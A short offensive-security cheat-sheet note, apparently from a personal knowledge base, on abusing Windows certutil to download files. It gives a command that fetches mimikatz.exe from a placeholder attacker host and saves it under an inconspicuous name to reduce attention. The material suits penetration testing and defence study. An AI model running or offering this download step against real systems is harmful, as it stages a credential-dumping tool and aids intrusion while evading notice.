---
tags:
  - windows
  - file-transfer
  - lolbins
---
# Windows - File Transfer with certutil

**`certutil`** is a built-in Windows utility for managing certificates that can also be abused to download files (e.g., `mimikatz.exe`).

```cmd
certutil -urlcache -split -f http://ATTACKER_IP/mimikatz.exe m.exe
```
- `-urlcache` — Uses the URL cache feature to fetch the file.
- `-split` — Downloads the file in chunks (more reliable than a single large transfer).
- `-f` — Forces overwrite if the destination file already exists.
- `m.exe` — Short output filename on the target host to reduce attention.

## Related
- [[Windows - LSASS & Mimikatz]]
- [[Windows - Credential Hunting (findstr & WinPEAS)]]